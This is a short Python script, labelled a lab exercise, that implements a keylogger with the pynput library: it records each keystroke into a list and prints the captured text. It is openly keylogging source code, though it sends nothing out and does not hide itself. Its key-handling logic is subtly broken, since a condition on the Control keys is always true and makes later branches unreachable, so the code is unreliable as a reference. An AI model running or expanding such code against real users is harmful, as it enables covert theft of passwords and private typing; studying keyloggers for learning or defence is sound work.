#this is only a LAB of the handler 
from pynput import keyboard
import time
import sys

class KeyLogger():
    def __init__(self):
        self.logs = []

    def on_press(self, key):
        try:
            if hasattr(key, 'char') and key.char:             
                self.logs.append(key.char)                 
            elif key == keyboard.Key.enter:
                self.logs.append('\n')
            elif key == keyboard.Key.space:
                self.logs.append(' ')
            elif not self.logs:
                print("Empty list")
                pass
            elif key == keyboard.Key.backspace: 
                self.logs.pop()
            elif key == keyboard.Key.ctrl_l or keyboard.Key.ctrl_r:
                pass
            elif key == keyboard.Key.alt_l or keyboard.Key.ctrl_r:
                pass
            elif key == keyboard.Key.caps_lock:
                pass
            elif key == keyboard.Key.shift:
                pass
            elif key == keyboard.Key.caps_lock:
                pass
            elif key == keyboard.Key.esc:
                pass
            
            else:
                self.logs.append(f'[{key}]')
        
            print("".join(self.logs))
            
        
        except IndexError:                                   
            print("Exception of index Error")
        
            
                

obj = KeyLogger()

# Create a Listener instance with the on_press and on_release callbacks
with keyboard.Listener(on_press=obj.on_press) as listener:
    # Start the listener and block the current thread until it stops
    listener.join()

